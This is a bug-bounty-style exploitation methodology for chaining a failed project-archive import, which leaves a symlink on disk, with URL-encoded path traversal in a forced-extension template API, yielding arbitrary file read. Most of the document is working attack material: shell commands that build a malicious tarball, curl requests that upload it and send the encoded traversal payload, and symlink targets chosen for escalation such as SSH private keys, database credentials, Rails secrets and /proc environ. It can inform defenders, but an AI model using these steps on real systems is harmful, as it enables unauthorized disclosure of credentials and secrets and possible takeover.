# Symlink Persistence via Failed Import Chained with Forced-Extension Path Traversal

## Overview

Platforms importing project archives (tar.gz, zip) may fail mid-import but leave temporary files — including symlinks — on disk at path disclosed in error response. When separate file-serving API appends fixed extension to user-controlled input and reads resulting path, two weaknesses chain: symlink named to match forced extension + URL-encoded traversal via template API = arbitrary local file read. Requires authenticated access to both features; yields P2-class impact (credential/secret disclosure).

---

## Indicators of Vulnerability

- Template/file-serving endpoint appending hard-coded extension to `:name` param (e.g., `/api/v4/templates/gitignores/:name` appending `.gitignore`)
- Endpoint accepts URL-encoded dot/slash sequences (`%2e`, `%2f`) without normalizing before building filesystem path
- Project/repository import feature processing tarballs or zips containing symlinks
- Import failure messages include full temporary directory path where extraction was staged
- Temporary import directories not cleaned up after failed import
- Rails-style route format parsing requiring file extension on traversal path (bypassable w/ `.a` or dummy suffix)

---

## Exploitation Methodology

### 1. Identify forced-extension file-serving endpoint

```
GET /api/v4/templates/gitignores/<name>
# Server internally does: File.read("/templates/gitignores/#{name}.gitignore")
```

Test URL-encoded traversal:
```bash
curl "https://target.example.com/api/v4/templates/gitignores/%2e%2e%2fsome-file%2ea"
```

### 2. Craft malicious project tarball

```bash
mkdir -p project/uploads
ln -s /etc/passwd project/uploads/link.gitignore
chmod 555 project/uploads  # read-only → import fails, leaves files on disk
echo '{"name":"probe"}' > project/project.json
echo '5' > project/VERSION
git init bare-repo
git -C bare-repo bundle create project/project.bundle --all
tar czf project.tar.gz -C project .
```

### 3. Upload tarball and trigger failed import

```bash
curl -s -X POST "https://target.example.com/api/v4/projects" \
  -H "Authorization: Bearer <token>" \
  -F "path=probe" \
  -F "file=@project.tar.gz"
# Expected: HTTP 4xx/5xx with error body containing temp path
```

### 4. Extract temporary path from error response

```
/var/app/shared/tmp/project_exports/<username>/probe-<uuid1>/<uuid2>/uploads/link.gitignore
```

Record `<uuid1>` and `<uuid2>`.

### 5. Build traversal payload

```bash
RAW="../../../public/uploads/../shared/tmp/project_exports/<username>/probe-<uuid1>/<uuid2>/uploads/link"
PAYLOAD=$(echo "$RAW" | sed 's/\./\%2e/g; s/\//\%2f/g')
curl "https://target.example.com/api/v4/templates/gitignores/${PAYLOAD}%2ea"
# %2ea = ".a" — satisfies Rails route format constraint without changing resolved filename
```

Server resolves path to symlink → follows to `/etc/passwd` → returns contents.

---

## Example Requests and Responses

**Error response (leaks temp path):**
```http
HTTP/1.1 422 Unprocessable Entity
{
  "message": "Import failed: Permission denied @ dir_s_mkdir - /var/app/shared/tmp/project_exports/testuser/probe-a1b2c3d4/f5e6a7b8/uploads"
}
```

**Successful traversal read:**
```http
HTTP/1.1 200 OK
{
  "name": "link",
  "content": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n..."
}
```

---

## Validation and Impact Demonstration

- CONFIRM: Test endpoint accepts URL-encoded sequences by traversing to known harmless file.
- EXPLOIT: Execute steps 1–5. Confirm response contains content from targeted system file.
- POC — escalate to sensitive files:

```bash
ln -sf /etc/app/secrets.yml project/uploads/link.gitignore   # Rails secret key
ln -sf /etc/app/database.yml project/uploads/link.gitignore  # DB credentials
ln -sf /home/git/.ssh/id_rsa project/uploads/link.gitignore  # SSH private key
ln -sf /proc/1/environ project/uploads/link.gitignore        # cloud creds
```

**Impact:** P2 (SSRF/LFI tier). Elevates to P1 if readable file enables RCE (writable deploy key, secret enabling code execution).

---

## Key Takeaways

- Import features extracting archives w/o atomic cleanup leave attacker-controlled filesystem objects on failed import. Template APIs concatenating user input w/ hard-coded extension create constrained traversal primitive — limited alone, exploitable w/ matching file on disk.
- Chain depends on recovering full temp path from error response. If platform sanitizes error messages, exploit is blind (UUID guessing not feasible).
- **Rails format suffix trick (`.a`):** Routes parse last dotted segment as response format. `%2ea` satisfies router while leaving resolved filename unchanged — generalizes to any framework performing format extraction before path resolution.
- P2 baseline; elevates to P1 if recovered secret (Rails `secret_key_base`, DB password, SSH private key) directly enables RCE or full ATO.
